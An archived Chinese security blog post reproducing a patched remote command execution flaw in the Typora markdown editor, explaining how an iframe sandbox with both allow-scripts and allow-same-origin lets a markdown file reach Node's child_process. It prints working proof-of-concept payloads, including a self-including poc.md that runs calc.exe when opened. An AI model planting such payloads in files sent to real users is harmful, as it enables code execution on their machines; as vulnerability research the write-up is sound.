---
title: Typora Remote Command Execution | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/typora-exec
published_at: '2018-12-20'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- remote
- command
- typora
summary: Typora是一个颜值和实力并存的markdown编辑器，我也在用。Typora基于Electron框架进行开发，今天看到了就复现下这个漏洞。
license: 版权归原作者所有
content_hash: sha256:8fba62e0a3353e09d8eb3b261518a3325514352739131b3cba0a57c7d4f45384
---

> **原文标题**：Typora Remote Command Execution | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/typora-exec>
> **发布日期**：2018-12-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[漏洞复现](/categories/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)

# Typora Remote Command Execution

Typora是一个颜值和实力并存的markdown编辑器，我也在用。Typora基于Electron框架进行开发，今天看到了就复现下这个漏洞。

Y4er2018年12月20日3 分钟阅读

[#remote](/tags/remote/)[#command](/tags/command/)[#typora](/tags/typora/)

文章目录

[漏洞分析](#漏洞分析)[后记](#后记)

Typora是一个颜值和实力并存的markdown编辑器，我也在用。Typora基于Electron框架进行开发，今天看到了就复现下这个漏洞。

## 漏洞分析

在基于Electron框架开发的应用中，如果说找到了XSS漏洞，那么基本上也完成了命令执行。那么我们进行XSS盲打之后并没有收获，原因是因为Typora的作者在开发的过程中用到了<https://github.com/cure53/DOMPurify> ，缓解了大部分的XSS攻击。

然鹅，`iframe`是一个神奇的标签，我们先来尝试下

```html
<iframe src="javascript:alert(1)"></iframe>
```

![插入iframe标签](./images/01.webp)

我们来看下输出的结果

![iframe输入结果](./images/02.webp)

可以看到，typora把iframe这个标签的src属性会当作相对路径进行处理，那么我们来包含下本地文件试试

新建poc.md输入

```html
<iframe src="./poc.html"></iframe>
```

同目录下的poc.html内容如下：

```javascript
<script>
        window.parent.top.alert(1)
</script>
```

弹窗！

![弹窗](./images/03.webp)

那么为什么弹窗呢？打开Devtools看下

Typora将我们的iframe标签解析成如下代码，其中`sendbox`是我们要注意的

```html
<iframe src="C:\Users\Y4er\Desktop\poc.html" allow-top-navigation="false" allow-forms="false" allowfullscreen="true" allow-popups="false" sandbox="allow-same-origin allow-scripts" onload="window.remoteOnLoad(this)" height="0" data-user-height="0"></iframe>
```

我们看下[HTML的文档](https://html.spec.whatwg.org/multipage/iframe-embed-object.html#attr-iframe-sandbox)中关于sendbox的说明，在html5中通过sendbox来提高iframe的安全性，而文档中也提到了

![sendbox说明](./images/04.webp)

如果`allow-scripts`和`allow-same-origin`同时被设置为sendbox的属性时，那么sendbox则形同虚设

那么我们修改下我们的poc来进行命令执行

```html
<script>
      //rce
        window.parent.top.require('child_process').execFile('C:/Windows/System32/calc.exe',function(error, stdout, stderr){
        if(error){
            console.log(error);
        }
        });
</script>
```

![弹出计算器](./images/05.webp)

我们捋一下思路，现在我们通过iframe的src属性引用同目录的poc.html文档，来执行命令。可是这就需要两个文件，一个poc.md，一个poc.html。繁琐，有没有办法做到一个文件就达到我们的命令执行的目的的？

**尝试srcdoc**

```html
<iframe srcdoc="<script>window.parent.top.alert(1)</script>"></iframe>
```

并没有效果，在Devtools中我们看到sendbox的属性被设置为空，那么这是默认应用所有的沙盒限制，srcdoc不可行

**尝试引入md文件**

poc.md

```markdown
<iframe src="./poc.md"></iframe>
```

cmd.md

```html
<script>
      //rce
        window.parent.top.require('child_process').execFile('C:/Windows/System32/calc.exe',function(error, stdout, stderr){
        if(error){
            console.log(error);
        }
        });
</script>
```

计算器被弹了出来

![熟悉的计算器](./images/06.webp)

也就是说我们现在能够引入md文件，这样的话我们代码执行的命令就可以直接放到poc.md中，然后自己iframe自己就可以达到命令执行的效果了。

**引用自己**

构造poc.md

```html
<iframe src="./poc.md"></iframe>
<script>
      //rce
        window.parent.top.require('child_process').execFile('C:/Windows/System32/calc.exe',function(error, stdout, stderr){
        if(error){
            console.log(error);
        }
        });
</script>
```

![弹弹弹](./images/07.webp)

现在我们把poc.md文件发给别人，只要他用typora打开，就会执行我们代码中的命令。

## 后记

这篇文章是我昨天晚上看到的，今天复现的时候发现点问题，列举下：

1. 平台限制 基于Electron框架开发只是在win上，mac和Linux就另当别论
2. 版本限制 我用0.9.60beta版本不能执行，看了Typora的[版本日志](https://typora.io/windows/dev_release.html)后发现在0.9.9.56 (beta)版本中才支持`video`, `iframe`, `kbd`, `details`, `ruby`这类标签，漏洞也产生在这个版本，而在0.9.9.57 (beta)版本中就对此漏洞进行了修复，限制太大

参考原文链接：<https://zhuanlan.zhihu.com/p/51768716>

[← 上一篇**Phpmyadmin4.8.0~4.8.3任意文件包含**](/posts/phpmyadmin-any-file-include/)

[下一篇 →**Scms企建v3二次注入任意文件下载**](/posts/scms-sql-download/)

Continue reading

## 相关文章

[漏洞复现](/categories/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)2019年2月16日2 分钟阅读

## [Ubuntu Dirty Sock 本地权限提升](/posts/ubuntu-dirty-sock/)

在2019年1月，由于snapd API中的错误，多个版本的Ubuntu被发现本地权限提升漏洞。

[#CVE](/tags/CVE/)[#ubuntu](/tags/ubuntu/)

[→](/posts/ubuntu-dirty-sock/)

[漏洞复现](/categories/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/)2019年1月7日1 分钟阅读

## [CVE-2017-8570 自动化](/posts/cve-2017-8570/)

CVE-2017-8570是一个PowerPoint演示文稿的漏洞，利用方法简单且危害较大。攻击者只需要将生成的恶意ppsx（ppsx是office2007版以后的演示文稿的保存格式）文档发送给用户，用户打开放映后就会中招。

[#CVE](/tags/CVE/)

[→](/posts/cve-2017-8570/)
